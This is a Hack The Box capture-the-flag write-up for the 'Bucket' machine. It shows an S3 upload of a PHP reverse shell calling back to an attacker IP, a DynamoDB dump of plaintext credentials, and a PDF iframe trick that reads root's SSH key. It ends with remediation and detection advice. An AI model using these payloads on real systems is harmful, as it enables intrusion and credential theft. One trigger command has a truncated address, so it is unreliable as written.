# Bucket — Hack The Box

* **Difficulty:** Medium
* **OS:** Linux (Ubuntu / AWS LocalStack Cloud Simulation)
* **Focus Areas:** AWS S3 Misconfigurations | DynamoDB Enumeration | LocalStack Cloud Exploitation | Privileged PHP/PDF Generation
* **Date Completed:** 2026-12-09

---

## 1. Executive Summary
**Bucket** demonstrates how misconfigured cloud storage and database permissions can be chained to compromise an underlying host infrastructure. Initial enumeration uncovered a web application backed by a local **AWS LocalStack** instance (`s3.bucket.htb`). An unauthenticated **AWS S3 bucket** with overly permissive `PutObject` write access allowed uploading a PHP web shell, yielding an initial foothold as `www-data`. Enumerating **AWS DynamoDB** tables exposed cleartext administrative credentials used to pivot laterally to system user `roy`. Finally, abusing an internal root-level PDF generation service that rendered user-controlled HTML from DynamoDB enabled arbitrary file read of `root`'s private SSH key (`/root/.ssh/id_rsa`).

---

## 2. Reconnaissance & Enumeration

### Port Scan (`nmap`)
```bash
nmap -sC -sV -p- -T4 <TARGET_IP> -oN nmap_bucket.txt
```
![!nmap](/images/bucket/1.png)
* **Port 22 (SSH):** OpenSSH
* **Port 80 (HTTP):** Apache HTTP Server (`bucket.htb`) hosting a static web application referencing `s3.bucket.htb`.

* Added `bucket.htb` and `s3.bucket.htb` to `/etc/hosts`.

Well looking at the source code of the website, there was the s3 bucket used to store the web content.
![!web](/images/bucket/2.png)
![!web-content](/images/bucket/3.png)

---

## 3. Initial Foothold (Unauthenticated S3 Write Access → Web Shell)

### Step 1: Enumerating S3 Buckets (`aws-cli`)
Using dummy AWS credentials (`aws configure`), enumerated available buckets via the custom LocalStack endpoint:

Could list the accessible s3 buckets and voila found the bucket named adserver
```bash
# List accessible S3 buckets
aws --endpoint-url=http://bucket.htb s3 ls

# List bucket contents
aws --endpoint-url=http://bucket.htb s3 ls s3://adserver --recursive
```
You could list items of the bucket. Moreover, you could download the files.
![!bucket](/images/bucket/8.png)
Well , the next step of course to test the system if `putObject` is allowed and voila it is indeed allowed.
![!buck](/images/bucket/6.png)
* **Finding:** The `adserver` bucket mirrored the public web root of `bucket.htb` and allowed unauthenticated file uploads. Moreover, the apache server sits which serve the website, and php gets executed by the server.
![!php-](/images/bucket/9.png)


### Step 2: Uploading a PHP Reverse Shell
Since Apache server excute PHP, lets try to upload the php rever shell and listen.
```bash
# Create a PHP reverse shell payload
echo '<?php system("bash -c '\''bash -i >& /dev/tcp/<YOUR_IP>/4444 0>&1'\''"); ?>' > shell.php

# Upload payload to the S3 bucket
aws --endpoint-url=http://bucket.htb s3 cp shell.php s3://adserver/shell.php

# Trigger the shell before the scheduled S3 cleanup cronjob runs
curl http://bucket.htb
```
![!reverse-shell](/images/bucket/10.png)
* **Result:** Obtained an interactive shell as `www-data`. Got the interactive shell using `script /dev/null -c bash`

---

## 4. Lateral Movement
Got into the shell lets find out what we can do, listing the directories :- found out there is the directory perhaps may be project named `bucket-app` but `cd` command is denied.
![!bucket-app](/images/bucket/11.png)

saw `+` symbol,  it is used for Access Control List (ACL) set. ACL's can be enumerated using getfacl utility.
![!bucket-app1](/images/bucket/12.png)

Ok, saw only `root` and `roy` have the permissions to this folder. Navigating to `/home/roy` there is the folder called project.
![!project](/images/bucket/13.png)
Enumerating this found out `db.php` interesting then saw it's using DynamoDB. DynamoDB is a NoSQL database service that supports key-value and document data structures
```
www-data@bucket:/home/roy/project$ cat /home/roy/project/db.php

<? php
require 'vendor/autoload.php';
date_default_timezone_set('America/New_York' );
use Aws\DynamoDb\DynamoDbClient;
use Aws\DynamoDb\Exception\DynamoDbException;
$client = new Aws\Sdk( [
'profile' => 'default',
'region' => 'us-east-1',
'version' => 'latest',
'endpoint' => 'http://localhost:4566'

1);

$dynamodb = $client->createDynamoDb():

```
* **Enumerating DynamoDB Tables:** Queried the LocalStack endpoint for NoSQL DynamoDB tables:
```bash
# List DynamoDB tables
aws --endpoint-url=http://bucket.htb dynamodb list-tables 
[!list-tables](/images/bucket/15.png)
# Dump items from the 'users' table
aws --endpoint-url=http://bucket.htb dynamodb scan --table-name users 
```
![!user](/images/bucket/16.png)

Well, well found the passwords, tried all of them one of them worked out.
* **Finding:** Extracted username and password pairs from the `users` table (`roy` / `[REDACTED_PASSWORD]`).

* **Lateral Movement:**
```bash
su - roy
```
![!switch-user](/images/bucket/17.png)
you can just switch the user to roy.
* **Result:** Authenticated as system user `roy` and retrieved `user.txt`.

---

## 5. Privilege Escalation (Privileged Cloud PDF Generator → Arbitrary File Read)
* **Internal Service Enumeration:** Enumerated local listening ports (`ss -tulpn`) and web directories (`/var/www/bucket-app`), identifying an internal admin application running on `127.0.0.1:8000` with `root` privileges.
* **Source Code Analysis:** Reviewing `/var/www/bucket-app/index.php` revealed that sending `POST` requests with `action=get_alerts` queried a DynamoDB table named `alerts`, passed the retrieved HTML content into **PD4ML** (a Java HTML-to-PDF converter), and wrote the resulting PDF to `/var/www/bucket-app/files/result.pdf`.
* **Exploitation Steps:**
```bash
# 1. Create the 'alerts' DynamoDB table with a malicious <iframe> pointing to /root/.ssh/id_rsa
aws --endpoint-url=http://bucket.htb dynamodb create-table \
  --table-name alerts \
  --attribute-definitions AttributeName=title,AttributeType=S AttributeName=data,AttributeType=S \
  --key-schema AttributeName=title,KeyType=HASH AttributeName=data,KeyType=RANGE \
  --provisioned-throughput ReadCapacityUnits=5,WriteCapacityUnits=5 \
  --region us-east-1

aws --endpoint-url=http://bucket.htb dynamodb put-item \
  --table-name alerts \
  --item '{"title": {"S": "Ransomware"}, "data": {"S": "<html><iframe src=\"file:///root/.ssh/id_rsa\"></iframe></html>"}}' \
  --region us-east-1

# 2. Trigger the root-privileged PDF generator
curl -X POST http://127.0.0 -d "action=get_alerts"

# 3. Extract the embedded private SSH key from the generated PDF
pdftotext /var/www/bucket-app/files/result.pdf -
```
* **Result:** Recovered `root`'s private SSH key, logged in via `ssh -i root_id_rsa root@bucket.htb`, and retrieved `root.txt`.

---

## 6. Defensive Remediation & Detection (Cloud / AI Security Lens)

### How to Fix
1. **Lock Down S3 Bucket Policies & ACLs:** Enable **S3 Block Public Access** at the account and bucket level, enforce strict **IAM Least Privilege** policies (`s3:PutObject` restricted to authenticated service roles), and never serve executable server-side code (`.php`) directly from an S3 web bucket.
2. **Secure DynamoDB & Secrets Management:** Never store plaintext passwords inside DynamoDB tables—use **AWS Secrets Manager** or **AWS Systems Manager Parameter Store** with KMS encryption, and restrict `dynamodb:Scan` / `dynamodb:PutItem` via IAM resource-level policies.
3. **Apply Principle of Least Privilege to Services:** Run internal reporting/PDF rendering services as a dedicated low-privilege service account rather than `root`, and sanitize HTML inputs to block local file inclusion (`file://`) inside PDF converters.

### How to Detect
* **AWS CloudTrail:** Enable CloudTrail data events for S3 and DynamoDB to alert on anomalous `PutObject` uploads (especially `.php`, `.sh`, or executable extensions), unauthenticated API calls, and unexpected `Scan` or `CreateTable` actions.
* **Host Monitoring (`auditd`):** Alert when web/document-rendering processes (`java` / `pd4ml`) attempt to read sensitive root files (`/root/.ssh/id_rsa` or `/etc/shadow`).

### AI & Cloud Infrastructure Takeaway
* In cloud-native ML/AI pipelines, **AWS S3** is the standard storage layer for training datasets, RAG knowledge bases, and serialized model weights (`.pt`, `.safetensors`, `.pkl`). Overly permissive `s3:PutObject` or `s3:GetObject` IAM policies allow attackers to poison training data, inject malicious model artifacts, or exfiltrate proprietary weights—making strict IAM boundaries and CloudTrail data-event monitoring critical controls.
